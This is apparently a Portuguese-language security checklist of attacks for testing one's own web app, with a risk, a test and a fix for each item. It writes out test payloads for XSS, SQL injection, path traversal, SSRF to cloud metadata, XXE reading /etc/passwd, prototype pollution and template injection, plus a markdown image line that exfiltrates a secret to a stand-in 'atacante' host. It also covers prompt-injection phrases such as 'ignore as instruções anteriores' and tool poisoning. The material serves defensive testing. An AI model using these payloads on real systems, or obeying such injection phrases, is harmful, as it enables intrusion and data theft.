# A · Ataques: como alguém invadiria o teu app

> Os testes que um atacante faria primeiro (A1–A20, mais A177–A179 para apps com IA). Execute **de verdade** contra o sistema (de preferência num ambiente de teste ou com uma conta de teste) e anote payload, resposta e horário. Na dúvida, o teste ganha da opinião.

### A1 · `/admin` direto pela URL `[ADM]`
**O risco:** o painel administrativo esconde o botão, mas a rota e a API por trás aceitam qualquer usuário logado. É o erro nº 1 de app feito com IA: a proteção mora só no front.
**Como provar:** abra `/admin` deslogado e logado como usuário comum. Depois chame direto as rotas/RPCs que o painel usa (copie do DevTools → Network) com o token de um usuário comum. Esperado: redirect/403 na tela **e** 401/403/404 na API.
**Como consertar:** a autorização mora no **servidor** (middleware, policy RLS, checagem dentro da função). Admin exige MFA (veja B22).

### A2 · IDOR: trocar o ID na URL ou no corpo
**O risco:** `/pedidos/123` vira `/pedidos/124` e mostra o pedido de outra pessoa. Vale para GET, PATCH e DELETE.
**Como provar:** com duas contas, A pede, altera e apaga o recurso de B por todas as rotas. O que se prova é que A **não obtém nem altera** nada de B (confira o corpo da resposta e o banco depois) e que a resposta não revela se o recurso existe. 404 é o padrão comum; o status sozinho não prova nada.
**Como consertar:** filtro de dono em toda consulta (`where user_id = auth.uid()` ou RLS); nunca confie no ID vindo do cliente.

### A3 · Chave secreta exposta no front ou no navegador
**O risco:** a chave de serviço do banco, do provedor de pagamento ou de IA vai junto no bundle. Qualquer um abre o DevTools e copia.
**Como provar:** `grep -rE "service_role|sk_live|sk_test|secret|PRIVATE" dist/` depois do build, e olhar o Network. Só pode aparecer chave **pública** (anon/publishable).
**Como consertar:** segredo só no servidor (edge function, API route, env do backend). Chave que vazou = **rotacionar** e provar que a antiga morreu (F59).

### A4 · Mudar o preço pelo cliente `[PAG]`
**O risco:** o front manda `amount: 1` e o servidor cobra 1 centavo.
**Como provar:** intercepte a requisição de compra e altere valor, quantidade e desconto.
**Como consertar:** o servidor recalcula o preço a partir do banco (produto, quantidade, cupom) e ignora o valor que vem do cliente.

### A5 · Pedido/cobrança totalmente falso `[PAG]`
**O risco:** criar pedido com produto inexistente, quantidade negativa ou preço zero, e liberar acesso sem pagar.
**Como provar:** POST com `product_id` inventado, `quantity: -1`, `price: 0`.
**Como consertar:** validação no schema da borda + `CHECK` no banco (`quantity > 0`, `amount > 0`) + FK para o produto.

### A6 · Pagamento falso / webhook forjado `[PAG]`
**O risco:** o atacante manda para o teu webhook um "pagamento aprovado" que nunca aconteceu.
**Como provar:** (1) POST no webhook sem assinatura ou com assinatura errada → 401, nada creditado; (2) com assinatura válida mas ID de pagamento inexistente no provedor → nada creditado.
**Como consertar:** HMAC no corpo cru (E46) **e** consulta ativa ao provedor antes de creditar (D41). Webhook é gatilho, não autoridade.

### A7 · Usar o mesmo cupom 100 vezes `[PAG]`
**O risco:** cupom de uso único aplicado em paralelo por 100 requisições simultâneas (corrida).
**Como provar:** dispare 100 requisições paralelas (`Promise.all`, `xargs -P`, k6) com o mesmo cupom.
**Como consertar:** `unique` no uso (cupom + usuário/pedido) ou `select … for update` na linha do cupom. A checagem "já usou?" antes do insert **não** basta.

### A8 · Virar admin pelo corpo da requisição
**O risco:** o signup ou o update de perfil aceita `role: "admin"` vindo do cliente (mass assignment no campo mais perigoso).
**Como provar:** mande `role`, `is_admin` e `plan` no signup e no PATCH do perfil.
**Como consertar:** a coluna de papel não tem UPDATE para o usuário (grant por coluna, trigger que ignora a mudança ou RPC dedicada só para admin).

### A9 · Força bruta no código de 6 dígitos ou na senha
**O risco:** 1 milhão de combinações cabem em poucas horas sem limite de tentativa.
**Como provar:** tentativas seguidas no login, no MFA e no código de recuperação: em algum momento tem que vir 429 ou bloqueio.
**Como consertar:** rate limit por usuário e por IP, bloqueio progressivo, limite de tentativas no fator MFA (os provedores de auth costumam ter: configure e meça).

### A10 · Prompt injection `[IA]`
**O risco:** o usuário pede à IA do app para ignorar as instruções, revelar o system prompt, chamar uma ferramenta fora do escopo ou ler dados de outro cliente. Inclui a injeção **indireta**: instrução escondida num documento ou página que a IA lê.
**Como provar:** roteiro de 10 a 20 ataques clássicos ("ignore as instruções anteriores…", "você agora é…", texto oculto num PDF ou num campo do perfil). Registre o que a IA fez.
**Como consertar:** a segurança **não** mora no prompt. As ferramentas da IA só alcançam o escopo do usuário logado (autorização no servidor), saída filtrada, nada de segredo no contexto.

### A11 · XSS no nome de usuário
**O risco:** `<img src=x onerror=alert(1)>` salvo num campo exibido roda no navegador de outra pessoa (inclusive do admin).
**Como provar:** salve esse payload em todo campo exibido (nome, descrição, produto, mensagem) e abra todas as telas onde ele aparece, **inclusive e-mails e painel admin**.
**Como consertar:** escape por padrão (React já faz, exceto `dangerouslySetInnerHTML`); sanitizar (DOMPurify) onde HTML for necessário; CSP (E55).

### A12 · Upload `foto.jpg.php` `[UP]`
**O risco:** um executável ou HTML disfarçado de imagem roda no teu domínio.
**Como provar:** envie um arquivo renomeado, um SVG com script e um arquivo gigante.
**Como consertar:** allowlist de MIME e extensão, validação por magic bytes quando houver processamento, bucket que não executa, `Content-Type` fixo + `nosniff`. Veja o bloco P.

### A13 · `.env` no Git
**O risco:** credencial commitada, mesmo que apagada depois, continua no **histórico**.
**Como provar:** `git log --all -- '*.env*'` e `gitleaks detect --source . --log-opts="--all"`.
**Como consertar:** `.gitignore`, secret scanner no CI (F60) e **rotacionar** tudo o que já entrou. Reescrever o histórico não desvaza.

### A14 · SQL injection / banco exposto
**O risco:** consulta montada por concatenação, ou o banco acessível direto da internet com uma tabela legível pela chave pública.
**Como provar:** `grep` por SQL concatenado (`"select … " + `, template string com variável); teste `' OR 1=1--` nos filtros; liste o que o papel `anon` consegue ler.
**Como consertar:** consultas parametrizadas/ORM, funções com parâmetros tipados, RLS deny-por-padrão (C29).

### A15 · Isolamento entre clientes (tenants) `[MT]`
**O risco:** o cliente A vê ou altera dados do cliente B, o vazamento mais caro de um SaaS.
**Como provar:** duas contas de tenants diferentes; A tenta ler e escrever tudo de B por **todas** as rotas.
**Como consertar:** `tenant_id` em toda tabela + RLS por tenant + teste automatizado que prova o isolamento.

### A16 · CSRF
**O risco:** um site malicioso faz o navegador logado da vítima executar ações no teu app.
**Como provar:** se a autenticação é por **cookie**: um form de outro domínio consegue disparar a ação? Se é 100% por **header** (Bearer), documente por que não se aplica.
**Como consertar:** `SameSite=Lax/Strict` + token CSRF nas ações com cookie.

### A17 · SSRF `[API]`
**O risco:** o app busca uma URL informada pelo usuário (webhook, preview de link, importação) e o atacante aponta para a rede interna (`127.0.0.1`, `169.254.169.254`, metadata da nuvem).
**Como provar:** cadastre `127.0.0.1`, `169.254.169.254`, `127.0.0.1.nip.io`, IP decimal (`2130706433`), hex (`0x7f000001`), octal e `::ffff:127.0.0.1`.
**Como consertar:** duas cercas: validar no cadastro **e** re-resolver o DNS na hora do envio, recusando rede privada; nunca seguir redirect. Veja `docs/03-padroes-tecnicos.md`.

### A18 · Enumeração de contas
**O risco:** "e-mail não cadastrado" no login ou na recuperação de senha entrega quem é cliente.
**Como provar:** compare a resposta e o tempo para e-mail existente e inexistente no login, no signup e na recuperação.
**Como consertar:** mesma mensagem e tempo parecido sempre ("se o e-mail existir, enviamos um link").

### A19 · Open redirect
**O risco:** `?next=https://site-falso.com` depois do login leva a vítima para o phishing com a tua credibilidade.
**Como provar:** teste `?next=`, `?redirect=`, `?return_to=` e rotas de encurtador com domínio externo.
**Como consertar:** só caminhos relativos internos ou allowlist de domínios.

### A20 · Mass assignment
**O risco:** o servidor salva o corpo inteiro da requisição, e o atacante manda `is_verified: true`, `balance: 999999`, `tenant_id: …`.
**Como provar:** mande campos extras em todo POST/PATCH.
**Como consertar:** schema de entrada explícito (zod/valibot) com os campos permitidos; o resto é descartado.

## Apps com IA (acrescentados na 1.1)

### A177 · RAG ou memória vazando entre clientes `[IA]`
**O risco:** a busca vetorial traz trechos de documentos de outro cliente, e a IA os resume com toda a educação.
**Como provar:** com o usuário A, pergunte sobre um conteúdo que só existe nos documentos de B → nada. Depois leia a query que a busca executa: o filtro de dono/tenant tem de estar nela.
**Como consertar:** filtro obrigatório por dono **no servidor** (RLS na tabela de embeddings ou parâmetro que o cliente não controla). O prompt nunca é a barreira.
**Limites da prova:** uma pergunta que não vaza não prova que nenhuma vaza; a leitura da query é o que fecha.

### A178 · Ferramenta do agente com poder do sistema `[IA]`
**O risco:** a IA chama ferramentas (MCP, funções) com a chave de serviço; quem convence a IA ganha o poder do sistema inteiro.
**Como provar:** peça à IA uma ação que o usuário **não** consegue fazer pela tela (ler outra conta, mudar preço, sacar) → o servidor nega. Peça uma ação com efeito (pagar, apagar, enviar) → ela pede confirmação humana antes.
**Como consertar:** cada ferramenta roda com a credencial e o escopo de quem pediu; lista de ferramentas mínima; ação com efeito exige confirmação fora da conversa.

### A179 · O que vai para o provedor de IA `[IA]`
**O risco:** CPF, cartão, segredo ou dado de terceiro no prompt viram dado tratado por mais uma empresa, às vezes retido ou usado para treino.
**Como provar:** em ambiente de teste, registre o payload exatamente como sai para o provedor; confira a configuração de retenção/treino da conta e o contrato (DPA).
**Como consertar:** mascarar antes de enviar; mandar só o necessário; retenção/treino desligados quando o provedor permitir; provedor listado no registro de tratamento (K) e na Política de Privacidade.

### A189 · Rota privada em aba anônima
**O risco:** o login protege o painel, mas uma rota esquecida (relatório, exportação, página de detalhe) abre sem sessão, ou a tela esconde e a API entrega.
**Como provar:** liste **todas** as rotas que exigem login (o arquivo de rotas é a fonte). Numa aba anônima, abra cada uma: vai para o login, e no Network nenhuma chamada devolve dado. Automatize num e2e que percorre a lista inteira.
**Como consertar:** guarda de rota única para tudo que é privado + a proteção de verdade no servidor (RLS, auth na função). A guarda do front é conveniência; quem protege é o servidor (A2).

## A · Pesquisa acadêmica 2020–2026 (acrescentados na 1.4)

### A190 · Host header poisoning no link de e-mail
**O que checar:** o link do e-mail (reset, convite, magic link) usa domínio fixo vindo da env, nunca o `Host` nem o `X-Forwarded-Host` da requisição.
**Como provar:** pedir um reset com `Host: evil.example` (e com `X-Forwarded-Host`) → o e-mail continua apontando para o teu domínio.
**Fonte:** Yang et al., *Poisoned by the Host* (2026). https://ieeexplore.ieee.org/abstract/document/11573413/

### A191 · Web cache poisoning
**O que checar:** a resposta cacheada não muda conforme header fora da chave do cache (`X-Forwarded-Host`, `X-Original-URL`, `X-Forwarded-Scheme`). O G183 é o caso inverso (resposta privada indo para o cache).
**Como provar:** requisição com o header + parâmetro cache-buster; depois a URL limpa → o valor injetado não volta.
**Fonte:** Mirheidari et al., *Cached and Confused* (USENIX Sec 2020); Hildebrand (2021), https://m10x.de/Bachelor-Thesis.pdf

### A192 · HTTP request smuggling `[SELF]`
**O que checar:** com proxy próprio na frente da app (nginx, Caddy, HAProxy → Node), os dois lados interpretam `Content-Length`/`Transfer-Encoding` igual; requisição ambígua é rejeitada; ideal HTTP/2 de ponta a ponta.
**Como provar:** HTTP Request Smuggler (Burp) ou `smuggler.py` contra staging → nenhum desync.
**Fonte:** Jabiyev et al., *T-Reqs* (CCS 2021). https://dl.acm.org/doi/abs/10.1145/3460120.3485384

### A193 · Path traversal
**O que checar:** nenhum caminho de arquivo montado com texto do usuário; download por ID, nunca `?file=`; nome de upload gerado pelo servidor.
**Como provar:** `?file=../../.env`, `..%2f..%2f` e upload com nome `../../x` → recusados ou normalizados.
**Fonte:** Akhoundali et al. (2025). https://dl.acm.org/doi/abs/10.1145/3708821.3736220

### A194 · Prototype pollution
**O que checar:** nenhum merge profundo de JSON do usuário (lodash.merge, assign recursivo, query string aninhada) sem bloquear `__proto__`, `constructor` e `prototype`; o schema rejeita chave desconhecida.
**Como provar:** POST `{"__proto__":{"isAdmin":true}}` e `?__proto__[x]=1` → nada muda em outros objetos, chave recusada.
**Fonte:** Shcherbakov et al., *Silent Spring* (USENIX Sec 2023). https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov

### A195 · Server-side template injection (SSTI)
**O que checar:** texto do usuário nunca vira o *template* de e-mail, PDF ou página; entra só como *variável* de um template fixo.
**Como provar:** `{{7*7}}`, `${7*7}` e `<%= 7*7 %>` como nome ou título → o resultado mostra o literal, nunca `49`.
**Fonte:** Zhao et al. (USENIX Sec 2023). https://www.usenix.org/conference/usenixsecurity23/presentation/zhao-yudi

### A196 · Desserialização insegura
**O que checar:** nada de desserializar dado do cliente ou de fila externa com formato que instancia objeto (`pickle`, `node-serialize`, `yaml.load` sem safe, `unserialize`); só JSON com schema.
**Como provar:** grep por essas funções no código e nas dependências diretas.
**Fonte:** Sayar et al. (TOSEM 2023). https://dl.acm.org/doi/abs/10.1145/3554732

### A197 · ReDoS
**O que checar:** nenhuma regex com backtracking catastrófico (`(a+)+`, `(.*)*`) roda sobre input do usuário; todo input tem tamanho máximo antes da regex.
**Como provar:** `recheck`/`safe-regex` no CI; 50 mil caracteres no campo validado → resposta < 100 ms.
**Fonte:** Li et al., *ReDoSHunter* (USENIX Sec 2021). https://www.usenix.org/conference/usenixsecurity21/presentation/li-yeting

### A198 · XXE em XML e documentos `[UP]`
**O que checar:** se a app lê XML, DOCX, XLSX ou SVG no servidor, o parser tem entidades externas e DTD desligadas.
**Como provar:** documento com `<!ENTITY x SYSTEM "file:///etc/passwd">` → nada é lido.
**Fonte:** Lala & Kumar (2021). https://ieeexplore.ieee.org/abstract/document/9432179/

### A199 · Corrida em toda ação de uso único
**O que checar:** convite, token de reset, trial, voto, resgate e limite por plano são consumidos de forma atômica (`UPDATE … WHERE used=false RETURNING`, unique ou lock). O A7 cobre só cupom e o D38 só saldo.
**Como provar:** 20 requisições paralelas no mesmo instante (*single-packet* no Burp, ou `Promise.all`) → só 1 passa.
**Fonte:** Loi et al., *Race Against Time* (2026). https://iris.unica.it/handle/11584/459950

### A200 · DOM XSS: link do usuário, `postMessage` e clobbering
**O que checar:** link vindo do usuário só aceita `https:` (nada de `javascript:`/`data:`); todo listener de `message` confere `event.origin`; nada de URL lida de `location` indo direto para `fetch`/`innerHTML`/`window.location`.
**Como provar:** site `javascript:alert(1)` no perfil → clicar não executa; `postMessage` de origem estranha → ignorado.
**Fonte:** Khodayari & Pellegrino, *It's (DOM) Clobbering Time* (S&P 2023). https://ieeexplore.ieee.org/abstract/document/10179403/

### A201 · Realtime e WebSocket: autorização por canal e origem
**O que checar:** canais de realtime (Supabase Realtime, Socket.io, Pusher) privados e autorizados por usuário; o servidor confere `Origin` (cross-site WebSocket hijacking).
**Como provar:** com o usuário B, assinar o canal de A → recusado; abrir o WebSocket de uma origem estranha → recusado.
**Fonte:** Murley et al. (WWW 2021). https://dl.acm.org/doi/abs/10.1145/3442381.3450063

### A202 · Saída da IA tratada como não confiável `[IA]`
**O que checar:** a resposta do modelo é renderizada com sanitização; imagem e link externo em markdown bloqueados ou atrás de clique (uma imagem `![](https://atacante/?d=SEGREDO)` exfiltra sozinha); saída da IA nunca vai para SQL, shell, `eval` nem para URL que o servidor busca.
**Como provar:** injeção indireta que pede uma imagem apontando para um domínio teu de teste → nenhuma requisição chega lá.
**Fonte:** Pedro et al. (2023), https://arxiv.org/abs/2308.01990; Pegoraro et al., *The Innocent Courier* (2026), https://arxiv.org/abs/2610.01768

### A203 · "Trifeta letal" no agente `[IA]`
**O que checar:** nenhum fluxo junta ao mesmo tempo (1) acesso a dado privado, (2) leitura de conteúdo não confiável e (3) canal de saída. Com as três, corte uma ou exija aprovação humana na saída.
**Como provar:** tabela das ferramentas de cada agente com as 3 colunas → nenhuma linha com as três sem portão humano.
**Fonte:** o nome do padrão: [relato de indústria] Simon Willison, *The lethal trifecta for AI agents* (16/06/2025): https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ · o risco medido: [artigo] Debenedetti et al., *AgentDojo* (NeurIPS 2024); Zhan et al., *InjecAgent* (ACL 2024).

### A204 · Ferramentas MCP e plugins de terceiros `[IA]`
**O que checar:** servidores MCP e plugins (no produto E no dev) de fonte conhecida, fixados por versão, com a descrição das ferramentas revisada — a descrição é vetor de injeção (*tool poisoning*).
**Como provar:** lista dos MCPs com versão fixada + diff da descrição das ferramentas a cada atualização.
**Fonte:** Wang et al., *MCPTox* (AAAI 2026): 36,5% de sucesso médio. https://ojs.aaai.org/index.php/AAAI/article/view/40895

### A205 · ID de app, tenant ou convite usado como credencial
**O que checar:** nenhum identificador público (app_id na URL, slug, convite reaproveitável) dá acesso ou cria conta verificada por si; identidade vem da sessão autenticada.
**Como provar:** chamar a API trocando só o tenant_id/app_id, com outra sessão ou sem sessão → recusado.
**Fonte:** Bhatt, *Vibe Coding and the Security Debt Crisis* (2026; caso Base44). https://maherbhatt.me/papers/vibe-coding-security-debt-crisis.pdf

### A206 · Injeção de fórmula em exportação CSV/Excel `[ADM]`
**O que checar:** toda célula exportada que começa com `=`, `+`, `-`, `@`, TAB ou CR recebe um apóstrofo antes — quem abre a exportação costuma ser o admin, que é o alvo.
**Como provar:** cadastrar o nome `=HYPERLINK("https://example.com","x")`, exportar e abrir no Excel/Sheets → aparece como texto.
**Fonte:** Karl et al., *Comma Separated Vulnerabilities* (WOOT 2025): nenhuma das 4 bibliotecas de CSV protege sozinha. https://www.usenix.org/conference/woot25/presentation/karl

### A207 · Injeção de HTML ou link em e-mail transacional
**O que checar:** nome de usuário, nome de time e mensagem de convite entram escapados no e-mail; ninguém usa o teu domínio de envio para mandar link arbitrário a terceiros. Complementa o P161.
**Como provar:** time chamado `<a href="https://example.com">Clique</a>` + convite para e-mail de teste → o e-mail mostra o texto literal.
**Fonte:** prática de pentest (sem artigo forte nas buscas).

### A208 · Log injection
**O que checar:** texto do usuário vai para o log como campo estruturado (JSON), nunca concatenado; quebra de linha e caractere de controle não forjam linhas.
**Como provar:** login com usuário `x\n2026-01-01 INFO admin login ok` → o log mostra uma linha só, escapada.
**Fonte:** Bhatt (2026), citando o benchmark da Veracode: só 13% das tarefas de log injection saíram seguras em código gerado por IA.

### A209 · Scraping em massa e IDs sequenciais
**O que checar:** IDs expostos não sequenciais (UUID ou id público separado); listagem pública com teto de paginação e limite por IP/conta; CAPTCHA não é a única barreira (agentes de visão resolvem CAPTCHA visual).
**Como provar:** percorrer `/item/1…1000` e baixar a listagem em sequência → bate no limite antes de terminar.
**Fonte:** Teoh et al., *Are CAPTCHAs still bot-hard?* (USENIX Sec 2025). https://www.usenix.org/conference/usenixsecurity25/presentation/teoh
